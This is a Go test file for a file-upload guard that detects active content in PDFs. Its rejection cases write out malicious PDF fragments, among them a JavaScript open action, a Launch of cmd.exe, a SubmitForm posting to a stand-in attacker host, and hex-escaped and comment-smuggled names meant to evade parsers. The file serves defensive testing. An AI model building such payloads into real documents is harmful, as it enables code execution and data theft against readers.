// SPDX-License-Identifier: MIT

package fileguard

import (
	"errors"
	"strings"
	"testing"
)

func pdfWith(body string) []byte {
	return []byte("%PDF-1.7\n1 0 obj\n<< " + body + " >>\nendobj\ntrailer << /Root 1 0 R >>\n%%EOF\n")
}

func TestVerify_RejectsPDFActiveContent(t *testing.T) {
	t.Parallel()

	cases := map[string]string{
		"javascript open action":  "/Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >>",
		"launch action":           "/Type /Catalog /OpenAction << /S /Launch /F (cmd.exe) >>",
		"additional action js":    "/Type /Page /AA << /O << /S /JS /JS (x) >> >>",
		"hex-escaped name":        "/Type /Catalog /OpenAction << /S /J#61vaScript /JS (x) >>",
		"embedded file":           "/Type /EmbeddedFile /Length 10",
		"embedded files tree":     "/Names << /EmbeddedFiles 2 0 R >>",
		"rich media":              "/Subtype /RichMedia",
		"xfa form":                "/AcroForm << /XFA 3 0 R >>",
		"submit form":             "/A << /S /SubmitForm /F (http://evil.example/) >>",
		"import data":             "/A << /S /ImportData /F (x.fdf) >>",
		"embedded goto":           "/A << /S /GoToE /T << /R /C /N (x) >> >>",
		"name at end of file":     "/Type /Catalog >>\n/JavaScript",
		"comment smuggled paren":  "% (\n/Type /Catalog /OpenAction << /S /JavaScript /JS (x) >>",
		"unclosed paren smuggle":  "(\n/Type /Catalog /OpenAction << /S /JavaScript /JS (x) >>",
		"escaped backslash close": "/Title (foo\\\\) /OpenAction << /S /JavaScript >>",
	}
	for name, body := range cases {
		_, err := Verify(pdfWith(body), "application/pdf")
		if !errors.Is(err, ErrUnsafeContent) || !strings.Contains(err.Error(), "PDF active content") {
			t.Errorf("%s: expected PDF active content rejection, got %v", name, err)
		}
	}
}

func TestVerify_AcceptsOrdinaryPDFs(t *testing.T) {
	t.Parallel()

	benign := map[string]string{
		"fit-page open action": "/Type /Catalog /OpenAction [3 0 R /Fit] /Pages 2 0 R",
		"uri link":             "/Type /Annot /Subtype /Link /A << /S /URI /URI (https://example.com) >>",
		"uri with js path":     "/Type /Annot /Subtype /Link /A << /S /URI /URI (https://developer.mozilla.org/en-US/docs/Web/JavaScript) >>",
		"text with js slash":   "/Title (Skills: TypeScript/JavaScript, React/JS \\(v19\\) (nested))",
		"comment with js word": "% /JavaScript /Launch\n/Type /Catalog",
		"lookalike names":      "/JSON /JavaScriptX /Launcher /XFAB /JS#ZZ /Font /Helvetica",
		"long name":            "/" + strings.Repeat("A", 40) + "JavaScript /Type /Catalog",
		"trailing hash":        "/Type /Catalog /Name#4",
		"empty name":           "/ /Type /Catalog",
	}
	for name, body := range benign {
		res, err := Verify(pdfWith(body), "application/pdf")
		if err != nil || res.DetectedMIME != "application/pdf" {
			t.Errorf("%s: expected ordinary PDF to pass, got %+v, %v", name, res, err)
		}
	}
}

func TestVerify_AllowPDFActiveContentOptOut(t *testing.T) {
	t.Parallel()

	data := pdfWith("/Type /Catalog /OpenAction << /S /JavaScript /JS (x) >>")
	res, err := New(WithAllowPDFActiveContent(true)).Verify(data, "application/pdf")
	if err != nil || res.DetectedMIME != "application/pdf" {
		t.Fatalf("expected opt-out to accept the PDF, got %+v, %v", res, err)
	}
}

func TestFindPDFActiveName_HexDecoding(t *testing.T) {
	t.Parallel()

	for in, want := range map[string]string{
		"/#4A#53":          "JS",
		"/#4a#53 x":        "JS",
		"/L#61unch(":       "Launch",
		"/Java#Script":     "",
		"/JavaScript%c":    "JavaScript",
		"no names here":    "",
		"/X#4":             "",
		"/A/B/C/RichMedia": "RichMedia",
	} {
		if got := findPDFActiveName([]byte(in)); got != want {
			t.Errorf("findPDFActiveName(%q) = %q, want %q", in, got, want)
		}
	}
}
